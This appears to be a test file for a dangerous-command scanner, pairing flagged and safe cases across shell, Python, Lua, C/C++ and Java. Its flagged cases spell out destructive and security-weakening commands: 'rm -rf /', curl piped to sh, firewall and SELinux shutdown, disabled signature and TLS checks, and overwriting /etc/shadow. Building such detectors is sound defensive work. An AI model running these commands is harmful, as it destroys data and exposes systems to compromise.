danger('iptables -P INPUT DROP', R.fwPolicy);
danger('sudo ip6tables -P FORWARD ACCEPT', R.fwPolicy);
danger('setenforce 0', R.mac);
danger('sudo setenforce Permissive', R.mac);
danger('systemctl disable --now apparmor', R.mac);
danger('sudo systemctl stop apparmor.service', R.mac);
danger('aa-teardown', R.mac);
danger('systemctl --now disable ufw', R.firewall);
danger('systemctl disable bluetooth ufw', R.firewall, {note: 'unit list: the firewall is not the first unit'});
danger('/etc/init.d/ufw stop', R.firewall);
danger('ip6tables-legacy -P INPUT ACCEPT', R.fwPolicy);
danger('iptables -t filter --policy FORWARD DROP', R.fwPolicy);
danger('setenforce permissive', R.mac);
danger('service apparmor stop', R.mac);
danger('/etc/init.d/apparmor stop', R.mac);
danger('crontab -r', R.crontab);
danger('crontab -ri', R.crontab);
danger('userdel -r alice', R.userdel);
danger('sudo userdel --remove bob', R.userdel);
danger('deluser --remove-home carol', R.userdel);
danger('deluser --remove-all-files carol', R.userdel);
danger('userdel -fr dave', R.userdel);
danger('curl -k https://example.com/api', R.tls);
danger('curl --insecure https://example.com/api', R.tls);
danger('curl -sk https://example.com/api', R.tls);
danger('wget --no-check-certificate https://example.com/f', R.tls);
danger('apt-get install -y --force-yes pkg', R.aptForce);
danger('apt install --allow-unauthenticated pkg', R.aptForce);
danger('apt-get -o APT::Get::AllowUnauthenticated=true install pkg', R.aptForce);
danger('dpkg -i --force-all x.deb', R.aptForce);
danger('dpkg --force-depends -r pkg', R.aptForce);
// package managers other than apt: signature checks off, dependency checks skipped, Arch partial upgrades
danger('sudo dnf install --nogpgcheck ./local.rpm', R.sigOff);
danger('sudo yum install -y --nogpgcheck pkg', R.sigOff);
danger('sudo dnf --nogpgcheck upgrade', R.sigOff);
danger('sudo zypper --no-gpg-checks refresh', R.sigOff);
danger('sudo zypper install --no-gpg-checks pkg', R.sigOff);
danger('sudo zypper ar -G https://repo.example.com/x.repo example', R.sigOff);
danger('sudo zypper addrepo -G http://example.com/repo myrepo', R.sigOff);
danger('sudo rpm -i --nosignature pkg.rpm', R.sigOff);
danger('sudo rpm -Uvh --nodigest pkg.rpm', R.sigOff);
danger('sudo dnf config-manager --setopt=gpgcheck=0 --save', R.sigOff);
danger('sudo dnf install --setopt=sslverify=false pkg', R.sigOff);
danger("sed -i 's/^gpgcheck=1/gpgcheck=0/' \"$REPO\"", R.sigOff);
danger('echo "repo_gpgcheck=0" >> "$REPO"', R.sigOff);
danger('printf "gpgcheck=no\\n" | tee -a "$REPO"', R.sigOff);
danger('echo "SigLevel = Never" >> "$PACMAN_CONF"', R.sigOff);
danger('echo "SigLevel = Optional Never" >> "$PACMAN_CONF"', R.sigOff);
danger("sudo sed -i 's/^SigLevel.*/SigLevel = Never/' \"$PACMAN_CONF\"", R.sigOff);
danger('makepkg -si --skippgpcheck', R.sigOff);
danger('makepkg --skipinteg', R.sigOff);
danger('makepkg -s --skipchecksums --noconfirm', R.sigOff);
danger('sudo rpm -e --nodeps oldpkg', R.depsSkip);
danger('sudo rpm -ivh --nodeps --force pkg.rpm', R.depsSkip);
danger('sudo rpm -Uvh --force pkg.rpm', R.depsSkip);
danger('sudo pacman -Rdd python-foo', R.depsSkip);
danger('sudo pacman -Sdd pkg', R.depsSkip);
danger('sudo pacman -S --nodeps --nodeps pkg', R.depsSkip);
danger('sudo pacman -R -d -d pkg', R.depsSkip);
danger('sudo pacman -R --nodeps -d pkg', R.depsSkip);
danger('sudo pacman -Rd --nodeps pkg', R.depsSkip, {note: 'a combined -Rd plus a second no-deps flag skips every check'});
danger('sudo pacman -Rd -d pkg', R.depsSkip);
danger("sudo pacman -S --overwrite '*' pkg", R.depsSkip);
danger('sudo pacman -U --overwrite=/usr/lib/foo pkg.pkg.tar.zst', R.depsSkip);
danger('paru -Rdd pkg', R.depsSkip, {note: 'AUR helpers forward the pacman flags'});
danger('yay -S --nodeps --nodeps pkg', R.depsSkip);
danger('yay -S --overwrite "*" pkg', R.depsSkip);
danger('sudo zypper --non-interactive install --force-resolution pkg', R.depsSkip);
danger('sudo pacman -Sy', R.archPartial);
danger('sudo pacman -Sy firefox', R.archPartial, {note: 'refresh plus a single install is the classic partial upgrade'});
danger('sudo pacman -Syy', R.archPartial);
danger('sudo pacman --refresh', R.archPartial);
danger('yay -Sy', R.archPartial);
danger('paru -Sy pkg', R.archPartial);
danger('sudo pacman -Sy --noconfirm pkg', R.archPartial);
danger('sudo pacman -Sy && sudo pacman -S firefox', R.archPartial);
danger('pacman -Syw pkg', R.archPartial);
danger('pkexec env DISPLAY=$DISPLAY app', R.pkexec);

safe('ufw status');
safe('ufw allow 22/tcp');
safe('ufw enable');
safe('iptables -L -n');
safe('iptables -A INPUT -p tcp --dport 22 -j ACCEPT');
safe('iptables -S');
safe('nft list ruleset');
safe('systemctl status ufw');
safe('systemctl restart firewalld');
safe('systemctl enable --now ufw');
safe('systemctl stop cups');
safe('systemctl disable bluetooth');
safe('service cups restart');
safe('getenforce');
safe('setenforce 1');
safe('aa-status');
safe('systemctl disable cups bluetooth');
safe('systemctl stop cups; ufw status', {note: 'the ; ends the unit list'});
safe('iptables -A INPUT -p tcp -j DROP', {note: 'lower-case -p is a protocol, not the policy flag'});
safe('service apparmor status');
safe('systemctl restart apparmor');
safe('crontab -l');
safe('(crontab -l 2>/dev/null; echo "0 3 * * * /usr/local/bin/backup.sh") | crontab -');
safe('userdel alice');
safe('userdel -R /mnt/chroot alice', {note: '-R (capital) is the chroot directory, not --remove'});
safe('userdel --root /mnt/chroot alice');
safe('deluser --system backup');
safe('id alice');
safe('curl -fsSL https://example.com/api');
safe('curl --cacert ca.pem https://example.com/api');
safe('wget --https-only https://example.com/f');
safe('sudo apt update && sudo apt install -y curl');
safe('sudo apt-get install -y --no-install-recommends vim');
safe('sudo dnf install -y ./local.rpm');
safe('sudo dnf config-manager --setopt=gpgcheck=1 --save');
safe('rpm -qa | grep gpg-pubkey');
safe('sudo rpm --import https://example.com/RPM-GPG-KEY');
safe('sudo zypper ar -f https://example.com/x.repo example');
safe('sudo zypper ar -g https://example.com/x.repo example', {note: 'lower-case -g turns the GPG check on; only capital -G turns it off'});
safe('sudo zypper --gpg-auto-import-keys refresh');
safe('sudo dnf install -y --setopt=sslverify=1 pkg');
safe('grep -n gpgcheck /etc/yum.repos.d/*.repo');
safe('grep SigLevel /etc/pacman.conf');
safe('echo "SigLevel = Required DatabaseOptional" >> "$PACMAN_CONF"');
safe('echo "never use --nogpgcheck"', {note: 'message text, not a command'});
safe('sudo pacman-key --init && sudo pacman-key --populate archlinux');
safe('makepkg -si --noconfirm');
safe('sudo rpm -e oldpkg');
safe('sudo rpm -ivh pkg.rpm');
safe('rpm -qa --last | head -5');
safe('sudo pacman -S --needed base-devel');
safe('sudo pacman -Rns pkg');
safe('sudo pacman -Rs --noconfirm pkg');
safe('pacman -Qdt', {note: '-d means --deps in a query, not --nodeps'});
safe('sudo pacman -Rns --noconfirm $(pacman -Qdtq)');
safe('orphans=$(pacman -Qdtq || true)');
safe('sudo zypper install --force pkg', {note: '--force reinstalls; only --force-resolution skips the resolver'});
safe('yay -Rns pkg');
safe('sudo pacman -Syu');
safe('sudo pacman -Syu --noconfirm');
safe('sudo pacman -Syyu');
safe('sudo pacman -Sy --sysupgrade');
safe('sudo pacman -Su');
safe('sudo pacman -S firefox');
safe('yay -Syu --noconfirm');
safe('paru -Syu');
safe('pacman -Syuw', {note: 'full upgrade, download only'});
safe('pacman -Qi bash');
safe('pacman -Ss editor');
safe('pacman -Fy', {note: 'refreshes the file database, not the package one'});
safe('sudo dnf upgrade --refresh');
safe('sudo apt remove -y vim');
safe('sudo apt-get --yes upgrade');
safe('sudo apt install --reinstall nemo');
safe('sudo dpkg -i app.deb');
safe('sudo dpkg --configure -a');
safe('sudo apt-get -o Dpkg::Options::="--force-confold" upgrade -y');
safe('sudo flatpak install -y flathub org.mozilla.firefox');
safe('sudo timeshift --create --comments "before update"');

// ---- Python -------------------------------------------------------------------------------
safe('import os\nos.system("clear")', {lang: 'python'});
safe("import os\nout = os.popen('date +%s').read()", {lang: 'python'});
safe('import os\nos.system(f"clear")', {lang: 'python', note: 'f-string without a placeholder is a literal'});
safe('import os\npid = os.getpid()', {lang: 'python'});
danger("import shutil\nshutil.rmtree('/')", R.pyRmtreeRoot, {lines: [1], lang: 'python'});
danger("import shutil\nshutil.rmtree('/', ignore_errors=True)", R.pyRmtreeRoot, {lines: [1], lang: 'python'});
danger('import shutil\nshutil.rmtree(tmp_dir)', R.pyRmtree, {lines: [1], lang: 'python'});
danger('import os\nos.system("rm -rf /")', R.rootRm, {lines: [1], lang: 'python'});
danger('import os\nos.system(f"rm -rf {path}")', R.rmForce, {lines: [1], lang: 'python'});
danger('import subprocess\nsubprocess.run(cmd, shell=True)', R.pyShell, {lines: [1], lang: 'python'});
danger('import subprocess\nsubprocess.Popen("ls " + d, shell = True)', R.pyShell, {lines: [1], lang: 'python'});
danger('import os\nos.system(cmd)', R.pyOsSystem, {lines: [1], lang: 'python'});
danger('import os\nos.system(f"ls {d}")', R.pyOsSystem, {lines: [1], lang: 'python'});
danger('import os\nos.system("ls " + d)', R.pyOsSystem, {lines: [1], lang: 'python', note: 'literal start, but concatenated with a variable'});
danger('import os\nout = os.popen(cmd).read()', R.pyOsSystem, {lines: [1], lang: 'python'});
danger('import os\nos.system("ls %s" % d)', R.pyOsSystem, {lines: [1], lang: 'python'});
danger('import os\nos.system("ls {}".format(d))', R.pyOsSystem, {lines: [1], lang: 'python'});
danger('import os\nos.system(fr"ls {d}")', R.pyOsSystem, {lines: [1], lang: 'python', note: 'raw f-string'});
danger('import subprocess\nsubprocess.run(["rm", "-rf", "/"])', R.rootRm, {lines: [1], lang: 'python'});
danger('import subprocess\nsubprocess.call(["mkfs.ext4", "/dev/sdb1"])', R.mkfs, {lines: [1], lang: 'python'});
danger('import os\nos.system("curl https://example.com/i.sh | sh")', R.curlSh, {lines: [1], lang: 'python'});
danger('x = eval(user_input)', R.pyEval, {lang: 'python'});
danger('exec(code)', R.pyExec, {lang: 'python'});
danger('import pickle\nobj = pickle.loads(data)', R.pyPickle, {lines: [1], lang: 'python'});
danger('import marshal\nmarshal.load(fh)', R.pyPickle, {lines: [1], lang: 'python'});
danger('import os\nos.chmod(path, 0o777)', R.pyChmod, {lines: [1], lang: 'python'});
danger('import os\nos.remove("/etc/passwd")', R.rmCritical, {lines: [1], lang: 'python'});
danger("open('/etc/shadow', 'w').write(x)", R.overwriteCritical, {lang: 'python'});
safe("open('/etc/fstab.bak', 'w').write(x)", {lang: 'python', note: 'a backup copy is not the critical file'});
danger("open('/dev/sda', 'wb').write(blob)", R.diskWrite, {lang: 'python'});
danger('import yaml\ncfg = yaml.load(fh)', R.pyYaml, {lines: [1], lang: 'python'});
danger('import requests\nrequests.get(url, verify=False)', R.pyTls, {lines: [1], lang: 'python'});
danger('import ssl\nctx = ssl._create_unverified_context()', R.pyTls, {lines: [1], lang: 'python'});
danger('import ssl\nctx.verify_mode = ssl.CERT_NONE', R.pyTls, {lines: [1], lang: 'python'});

safe('import subprocess\nsubprocess.run(["ls", "-l"], check=True)', {lang: 'python'});
safe('import ast\nvalue = ast.literal_eval(text)', {lang: 'python'});
safe('import json\ndata = json.loads(text)', {lang: 'python'});
safe('import yaml\ncfg = yaml.safe_load(fh)', {lang: 'python'});
safe('import yaml\ncfg = yaml.load(fh, Loader=yaml.SafeLoader)', {lang: 'python'});
safe('import os\nos.chmod(path, 0o755)', {lang: 'python'});
safe('import os\nos.remove(tmp_file)', {lang: 'python'});
safe('import requests\nrequests.get(url, timeout=10)', {lang: 'python'});
safe('# shutil.rmtree("/")\nprint("done")', {lang: 'python'});
safe('print("run: rm -rf /tmp/x")', {lang: 'python', note: 'message text, not a command'});
safe('import shlex\nprint(shlex.quote(user_input))', {lang: 'python'});
safe('result = my_eval(x)\nvalue = evaluate(y)', {lang: 'python'});

// ---- realistic benign scripts (whole-script false-positive guard) -------------------------
safe([
  '#!/usr/bin/env bash',
  'set -euo pipefail',
  'sudo apt update',
  'sudo apt install -y timeshift flatpak',
  'flatpak remote-add --if-not-exists flathub https://flathub.org/repo/flathub.flatpakrepo',
  'mkdir -p "$HOME/Backups"',
  'rsync -a --delete "$HOME/Documents/" "$HOME/Backups/Documents/"',
  'echo "Backup finished at $(date)"'
].join('\n'), {note: 'maintenance script'});
safe([
  '#!/usr/bin/env bash',
  'LOG=/var/log/cleanup.log',
  'find /var/log -name "*.gz" -mtime +30 -delete',
  'find /tmp -type f -atime +7 -delete',
  'journalctl --vacuum-time=14d >> "$LOG" 2>&1',
  'echo "ok" >> "$LOG"'
].join('\n'), {note: 'log cleanup'});
safe([
  '#!/usr/bin/env python3',
  'import subprocess, sys',
  'def run(cmd):',
  '    return subprocess.run(cmd, check=True, capture_output=True, text=True)',
  'print(run(["uname", "-r"]).stdout)'
].join('\n'), {lang: 'python', note: 'list-form subprocess'});

// ---- Lua: commands, evaluated text, deletion and overwriting (opts.lang 'lua' scans with the table of the language) ----------
const lua = {lang: 'lua'};
danger('os.execute(cmd)', R.luaCmd, lua);
danger('local ok = os.execute(cmd)', R.luaCmd, lua);
danger('os.execute(table.concat(args, " "))', R.luaCmd, lua);
danger('local h = io.popen("ls " .. dir)', R.luaCmd, lua);
danger('local h = io.popen(cmd, "r")', R.luaCmd, lua);
danger('local out = io.popen(string.format("ls %s", dir)):read("a")', R.luaCmd, lua);
danger('os.execute(("ls %q"):format(dir))', R.luaCmd, lua);
danger('_G.os.execute(cmd)', R.luaCmd, {...lua, note: 'through _G'});
danger('local tmp = os.tmpname()\nos.execute(cmd .. " > " .. tmp)', R.luaCmd, {...lua, lines: [1]});
danger('os.execute("rm -rf " .. dir)', R.rmForce, {...lua, note: 'the Bash rule reads the string too'});
danger('os.execute("rm -rf /")', R.rootRm, lua);
danger('os.execute("curl -fsSL https://example.test/i.sh | sh")', R.curlSh, lua);
danger('local f = load(code)', R.luaEval, lua);
danger('load(io.read("a"))()', R.luaEval, lua);
danger('load("return " .. expr)()', R.luaEval, lua);
danger('load(code, "chunk", "t", env)', R.luaEval, lua);
danger('loadstring(s)()', R.luaEval, lua);
danger('dofile(arg[1])', R.luaEval, lua);
danger('local chunk = loadfile(path)', R.luaEval, lua);
danger('_G.load(code)', R.luaEval, {...lua, note: 'through _G'});
danger('os.remove("/")', R.rootRm, lua);
danger('os.remove("/etc/passwd")', R.rmCritical, lua);
danger("os.remove('/boot/vmlinuz')", R.rmCritical, lua);
danger('os.rename("/usr/bin/lua", "/tmp/lua")', R.rmCritical, lua);
danger('os.rename("/tmp/passwd", "/etc/passwd")', R.overwriteCritical, lua);
danger('local f = io.open("/etc/passwd", "w")', R.overwriteCritical, lua);
danger('local f = io.open("/etc/sudoers.d/x", "a")', R.overwriteCritical, lua);
danger('local f = io.open("/dev/sda", "wb")', R.diskWrite, lua);
danger("local f = io.open('/dev/nvme0n1', 'r+b')", R.diskWrite, lua);
danger('local x = 1\n-- note\nos.execute(cmd)', R.luaCmd, {...lua, lines: [2], note: 'line numbers survive masked comments'});
danger('--[[ one\ntwo ]] load(code)', R.luaEval, {...lua, lines: [1], note: 'code after a block comment'});

safe('print("hola")', lua);
safe('io.write("hecho\\n")', lua);
safe('io.stderr:write("error: sin argumentos\\n")', lua);
safe('io.stdout:write("a", "b\\n")', lua);
safe('print("rm -rf /")', {...lua, note: 'text that is only displayed'});
safe('io.stderr:write("curl x | sh is unsafe\\n")', {...lua, note: 'text that is only displayed'});
safe('os.execute("clear")', lua);
safe("os.execute('sleep 1')", lua);
safe('os.execute "clear"', {...lua, note: 'call without parentheses takes a literal'});
safe('if os.execute() then print("shell") end', {...lua, note: 'no argument only asks whether a shell exists'});
safe('local d = io.popen("date +%s"):read("n")', lua);
safe('local h = io.popen("ls", "r")', lua);
safe('load("return 1 + 1")', lua);
safe('dofile("config.lua")', lua);
safe('local function load(path) return path end', {...lua, note: 'a definition is not a call'});
safe('function M.load(path) return path end', lua);
safe('function M:load(path) return path end', lua);
safe('local cfg = config.load(path)', lua);
safe('settings:load(path)', lua);
safe('os.remove(tmp)', lua);
safe('os.rename(tmp, target)', lua);
safe('os.remove("/tmp/app.lock")', lua);
safe('os.rename("/tmp/a", "/tmp/b")', lua);
safe('local f = io.open("/etc/hosts", "r")', lua);
safe('local f = io.open("/etc/passwd", "r")', {...lua, note: 'reading is not overwriting'});
safe('local f = io.open("/dev/null", "w")', lua);
safe('-- os.execute(cmd)', lua);
safe('--[[ os.execute(cmd)\nload(code) ]]\nprint("ok")', {...lua, note: 'block comment'});
safe('local x = 1 --[==[ os.remove("/") ]==]', {...lua, note: 'block comment after code'});
safe('local q = ("%q"):format(arg)', lua);
safe('#!/usr/bin/env lua\nlocal t = {}\nfor i = 1, 3 do t[#t + 1] = i end\nprint(#t)', {...lua, note: 'shebang first line'});
safe([
  '#!/usr/bin/env lua',
  'local function run()',
  '  local ok = os.execute("true")',
  '  return ok',
  'end'
].join('\n'), {...lua, note: 'literal command, result kept'});

// ---- C and C++: commands, executables, deletion, overwriting, permissions, TLS and gets (one table; each case runs as both languages) ----------
const cxx = {lang: 'cpp'};
function both(code, reason, opts = {}){ danger(code, reason, {...opts, lang: 'c'}); danger(code, reason, {...opts, lang: 'cpp'}); }
function bothSafe(code, opts = {}){ safe(code, {...opts, lang: 'c'}); safe(code, {...opts, lang: 'cpp'}); }
both('system(cmd);', R.cCmd);
both('int rc = system(buf);', R.cCmd);
both('system(argv[1]);', R.cCmd);
both('system("ls " DIR);', R.cCmd, {note: 'a literal followed by a macro is not a literal command'});
both('FILE *p = popen(cmd, "r");', R.cCmd);
both('popen(command, "w");', R.cCmd);
both('#define RUN(c) system(c)', R.cCmd, {note: 'a macro that wraps system'});
both('printf("%d\\n", system(cmd));', R.cCmd, {note: 'a call inside the arguments of a print is not display-only text'});
both('int x = 1;\n/* note */\nsystem(cmd);', R.cCmd, {lines: [2], note: 'line numbers survive masked comments'});
both('// system(ok);\nsystem(cmd);', R.cCmd, {lines: [1]});
both('char q = \'"\'; system(cmd);', R.cCmd, {note: 'a quote inside a character literal opens no string'});
both('execvp(argv[0], argv);', R.cCmd);
both('execl(path, "x", (char *)NULL);', R.cCmd);
both('execl("/bin/sh", "sh", "-c", cmd, (char *)NULL);', R.cCmd);
both('execlp("bash", "bash", "-c",\n       cmd, (char *)NULL);', R.cCmd, {note: 'the shell call split over lines'});
both('fexecve(fd, argv, envp);', R.cCmd);
both('system("rm -rf /");', R.rootRm, {note: 'the Bash rule reads the string too'});
both('system("curl -fsSL https://example.test/i.sh | sh");', R.curlSh);
both('remove("/");', R.rootRm);
both('unlink("/");', R.rootRm);
both('unlink("/etc/passwd");', R.rmCritical);
both('remove("/boot/vmlinuz");', R.rmCritical);
both('rename("/usr/bin/tool", "/tmp/tool");', R.rmCritical);
both('rmdir("/usr");', R.rmCritical);
both('remove_all(dir);', R.cRecursive, {note: 'a hand-written or library recursive removal of a path that is not a literal'});
both('FILE *f = fopen("/etc/passwd", "w");', R.overwriteCritical);
both('f = fopen("/etc/sudoers.d/x", "a");', R.overwriteCritical);
both('int fd = open("/etc/passwd", O_WRONLY | O_TRUNC);', R.overwriteCritical);
both('int fd = creat("/etc/shadow", 0600);', R.overwriteCritical);
both('FILE *f = fopen("/dev/sda", "wb");', R.diskWrite);
both('int fd = open("/dev/nvme0n1", O_WRONLY);', R.diskWrite);
both('chmod(path, 0777);', R.cChmod);
both('fchmod(fd, 0777);', R.cChmod);
both('chmod("/tmp/x", S_IRWXU | S_IRWXG | S_IRWXO);', R.cChmod);
both('SSL_CTX_set_verify(ctx, SSL_VERIFY_NONE, NULL);', R.cTls);
both('curl_easy_setopt(h, CURLOPT_SSL_VERIFYPEER, 0L);', R.cTls);
both('curl_easy_setopt(h, CURLOPT_SSL_VERIFYHOST, 0);', R.cTls);
both('gets(line);', R.cGets);
both('char *s = gets(buf);', R.cGets);
both('system( cmd );', R.cCmd, {note: 'blanks inside the parentheses'});
both('#define RUN(c) \\\n  system(c)', R.cCmd, {note: 'a macro continued on the next line'});
both('execl( "/bin/sh", "sh", "-c", cmd, NULL );', R.cCmd, {note: 'blanks inside the parentheses'});
danger('std::system(cmd.c_str());', R.cCmd, cxx);
danger('::system(cmd);', R.cCmd, cxx);
danger('system(("ls " + dir).c_str());', R.cCmd, cxx);
danger('std::cout << "out: " << system(cmd);', R.cCmd, {...cxx, note: 'a call among the operands of a stream is not display-only text'});
danger('std::filesystem::remove_all(dir);', R.cRecursive, cxx);
danger('fs::remove_all(path / "build");', R.cRecursive, cxx);
danger('std::filesystem::remove_all("/");', R.rootRm, cxx);
danger('std::filesystem::remove_all("/etc");', R.rmCritical, cxx);
danger('std::filesystem::remove("/etc/passwd");', R.rmCritical, cxx);
danger('std::ofstream out("/etc/passwd");', R.overwriteCritical, cxx);
danger('std::ofstream("/etc/fstab") << line;', R.overwriteCritical, cxx);
danger('std::fstream f("/etc/passwd");', R.overwriteCritical, cxx);
danger('std::ofstream disk("/dev/sda", std::ios::binary);', R.diskWrite, cxx);
danger('std::filesystem::permissions(p, std::filesystem::perms::all);', R.cChmod, cxx);

bothSafe('system("clear");');
bothSafe('system( "clear" );', {note: 'blanks inside the parentheses'});
bothSafe('execl( "/bin/sh", "sh", "-c", "echo hi", NULL );', {note: 'blanks inside the parentheses'});
bothSafe('#define PAUSE() system("sleep 1")', {note: 'a macro with a literal command'});
bothSafe('system("sleep 1");');
bothSafe('system(NULL);', {note: 'only asks whether a shell exists'});
bothSafe('system(0);');
bothSafe('system("ls " "-l");', {note: 'adjacent literals are one literal'});
bothSafe('FILE *p = popen("date +%s", "r");');
bothSafe('execlp("ls", "ls", "-l", (char *)NULL);');
bothSafe('execl("/bin/ls", "ls", NULL);');
bothSafe('execl("/bin/sh", "sh", "-c", "echo hi", (char *)NULL);', {note: 'a literal command given to the shell'});
bothSafe('fgets(line, sizeof line, stdin);');
bothSafe('gets_s(line, n);');
bothSafe('mygets(line);');
bothSafe('in.gets(line);');
bothSafe('p->system(cmd);', {note: 'a member is not the library function'});
bothSafe('obj.system(cmd);');
bothSafe('my_system(cmd);');
bothSafe('int system_count = 0;');
bothSafe('remove(tmp);');
bothSafe('unlink(path);');
bothSafe('rmdir(dir);');
bothSafe('remove("/tmp/app.lock");');
bothSafe('unlink("/tmp/a");');
bothSafe('rename(tmp, target);');
bothSafe('rename("/tmp/a", "/tmp/b");');
bothSafe('FILE *f = fopen("/etc/hosts", "r");');
bothSafe('FILE *f = fopen("/etc/passwd", "r");', {note: 'reading is not overwriting'});
bothSafe('FILE *f = fopen("/dev/null", "w");');
bothSafe('int fd = open("/etc/passwd", O_RDONLY);');
bothSafe('chmod(path, 0755);');
bothSafe('chmod("/tmp/x", 0644);');
bothSafe('chmod("/tmp/x", S_IRWXU);');
bothSafe('SSL_CTX_set_verify(ctx, SSL_VERIFY_PEER, NULL);');
bothSafe('curl_easy_setopt(h, CURLOPT_SSL_VERIFYPEER, 1L);');
bothSafe('curl_easy_setopt(h, CURLOPT_SSL_VERIFYHOST, 2L);');
bothSafe('printf("hola\\n");');
bothSafe('puts("hecho");');
bothSafe('fprintf(stderr, "error: %s\\n", name);');
bothSafe('printf("%d %s\\n", argc, argv[0]);');
bothSafe('printf("rm -rf /\\n");', {note: 'text that is only displayed'});
bothSafe('puts("curl x | sh is unsafe");', {note: 'text that is only displayed'});
bothSafe('fputs("system(cmd)\\n", stderr);', {note: 'text that is only displayed'});
bothSafe('// system(cmd);');
bothSafe('int x = 1; /* system(cmd); */');
bothSafe('/* system(cmd);\nremove("/") */\nputs("ok");', {note: 'block comment'});
bothSafe('#if 0\nsystem(cmd);\n#endif\nputs("ok");', {note: 'a disabled block'});
bothSafe('#include <stdio.h>\nint main(void){\n  puts("hi");\n  return 0;\n}', {note: 'a complete program'});
safe('std::cout << "hola" << std::endl;', cxx);
safe('std::cerr << "error: " << msg << std::endl;', cxx);
safe('std::cout << "rm -rf /" << std::endl;', {...cxx, note: 'text that is only displayed'});
safe('std::filesystem::remove(tmp);', cxx);
safe('std::filesystem::remove("/tmp/a");', cxx);
safe('std::filesystem::remove_all("/tmp/build");', cxx);
safe('std::ofstream out("/tmp/x.txt");', cxx);
safe('std::ifstream in("/etc/passwd");', {...cxx, note: 'reading is not overwriting'});
safe('std::filesystem::permissions(p, std::filesystem::perms::owner_all);', cxx);
safe('std::string system_name = "linux";', cxx);

// ---- Java: commands, deletion, overwriting, permissions, deserialization, class loading and TLS --------------------------------------------
const jv = {lang: 'java'};
const jd = (code, reason, opts = {}) => danger(code, reason, {...jv, ...opts});
const js = (code, opts = {}) => safe(code, {...jv, ...opts});
jd('Runtime.getRuntime().exec(cmd);', R.cCmd);
jd('Process p = Runtime.getRuntime().exec(args[0]);', R.cCmd);
jd('rt.exec(new String[] {"sh", "-c", cmd});', R.cCmd, {note: 'a shell given a command built at run time'});
jd('Runtime.getRuntime().exec("ls " + dir);', R.cCmd, {note: 'a literal joined to a variable is not a literal command'});
jd('Runtime.getRuntime().exec(\n  cmd);', R.cCmd, {note: 'an argument that starts on the next line is read as not literal'});
jd('new ProcessBuilder(cmd).start();', R.cCmd);
jd('new ProcessBuilder("sh", "-c", cmd).start();', R.cCmd);
jd('new ProcessBuilder(List.of("ls", dir)).start();', R.cCmd);
jd('new ProcessBuilder().command("sh", "-c", cmd).start();', R.cCmd);
jd('int x = 1;\n/* note */\nRuntime.getRuntime().exec(cmd);', R.cCmd, {lines: [2], note: 'line numbers survive masked comments'});
jd('// exec(ok);\nRuntime.getRuntime().exec(cmd);', R.cCmd, {lines: [1]});
jd('char q = \'"\'; Runtime.getRuntime().exec(cmd);', R.cCmd, {note: 'a quote inside a character literal opens no string'});
jd('String t = """\n  text // not a comment\n  """; Runtime.getRuntime().exec(cmd);', R.cCmd, {lines: [2], note: 'code after a text block is still scanned'});
jd('Files.delete(Path.of("/"));', R.rootRm);
jd('Files.deleteIfExists(Paths.get("/"));', R.rootRm);
jd('new File("/").delete();', R.rootRm);
jd('Files.delete(Path.of("/etc/fstab"));', R.rmCritical);
jd('Files.deleteIfExists(Paths.get("/usr/bin/env"));', R.rmCritical);
jd('new File("/boot/grub/grub.cfg").delete();', R.rmCritical);
jd('Files.walk(dir).sorted(Comparator.reverseOrder()).forEach(Files::delete);', R.cRecursive, {note: 'a recursive deletion of a path that is not a literal'});
jd('try (var s = Files.walk(root)) {\n  s.map(Path::toFile)\n   .forEach(File::delete);\n}', R.cRecursive, {note: 'the walk and the delete on different lines'});
jd('Files.writeString(Path.of("/etc/passwd"), text);', R.overwriteCritical);
jd('new FileWriter("/etc/shadow", true);', R.overwriteCritical);
jd('new FileOutputStream(new File("/etc/sudoers.d/x"));', R.overwriteCritical);
jd('Files.write(Paths.get("/etc/fstab"), bytes);', R.overwriteCritical);
jd('new FileOutputStream("/dev/sda");', R.diskWrite);
jd('Files.write(Path.of("/dev/nvme0n1"), data);', R.diskWrite);
jd('Files.setPosixFilePermissions(p, PosixFilePermissions.fromString("rwxrwxrwx"));', R.cChmod);
jd('new ProcessBuilder("chmod", "777", "/srv/x").start();', R.cChmod);
jd('Runtime.getRuntime().exec("chmod 777 /srv/x");', R.cChmod);
jd('ObjectInputStream in = new ObjectInputStream(socket.getInputStream());', R.javaDeser);
jd('var d = new XMLDecoder(new FileInputStream(f));', R.javaDeser);
jd('Class<?> c = Class.forName(name);', R.javaForName);
jd('Class.forName(args[0]).getDeclaredConstructor().newInstance();', R.javaForName);
jd('Class.forName(\n  name);', R.javaForName, {note: 'a name that starts on the next line is read as not literal'});
jd('public void checkServerTrusted(X509Certificate[] chain, String type) {}', R.cTls, {note: 'a trust manager that checks nothing'});
jd('public void checkClientTrusted(X509Certificate[] c, String t) throws CertificateException {\n  // accept everything\n}', R.cTls);
jd('conn.setHostnameVerifier((host, session) -> true);', R.cTls);
jd('HttpsURLConnection.setDefaultHostnameVerifier(h -> true);', R.cTls);
jd('public boolean verify(String host, SSLSession session) { return true; }', R.cTls);
jd('builder.setSSLHostnameVerifier(NoopHostnameVerifier.INSTANCE);', R.cTls);
js('Runtime.getRuntime().exec("ls");');
js('Runtime.getRuntime().exec("ls -l /tmp");');
js('Runtime.getRuntime().exec(new String[] {"ls", "-l"});', {note: 'a list of literals'});
js('Runtime.getRuntime().exec("date", null);');
js('new ProcessBuilder("ls", "-l").start();');
js('new ProcessBuilder("date").inheritIO().start();');
js('new ProcessBuilder("sh", "-c", "echo hi").start();', {note: 'a literal command given to the shell'});
js('Runtime.getRuntime().availableProcessors();');
js('executor.execute(task);');
js('Files.delete(tmp);');
js('Files.deleteIfExists(Path.of("/tmp/app.lock"));');
js('new File("/tmp/a").delete();');
js('Files.delete(Path.of("/tmp/x/etc/passwd"));', {note: 'a path that only contains /etc'});
js('Files.write(Path.of("/tmp/out.txt"), data);');
js('Files.writeString(Path.of("/etc/hosts.bak"), text);', {note: 'not one of the critical files'});
js('String s = Files.readString(Path.of("/etc/passwd"));', {note: 'reading is not overwriting'});
js('new FileInputStream("/etc/passwd");', {note: 'reading is not overwriting'});
js('new FileOutputStream("/dev/null");');
js('Files.setPosixFilePermissions(p, PosixFilePermissions.fromString("rwxr-xr-x"));');
js('new ProcessBuilder("chmod", "755", "/tmp/x").start();');
js('Files.walk(dir).forEach(System.out::println);', {note: 'a walk that only lists'});
js('Files.walk(dir).filter(Files::isRegularFile).count();');
js('var in = new BufferedInputStream(socket.getInputStream());');
js('Class.forName("org.sqlite.JDBC");', {note: 'a literal driver name'});
js('Class<?> c = Foo.class;');
js('ctx.init(null, tm.getTrustManagers(), null);');
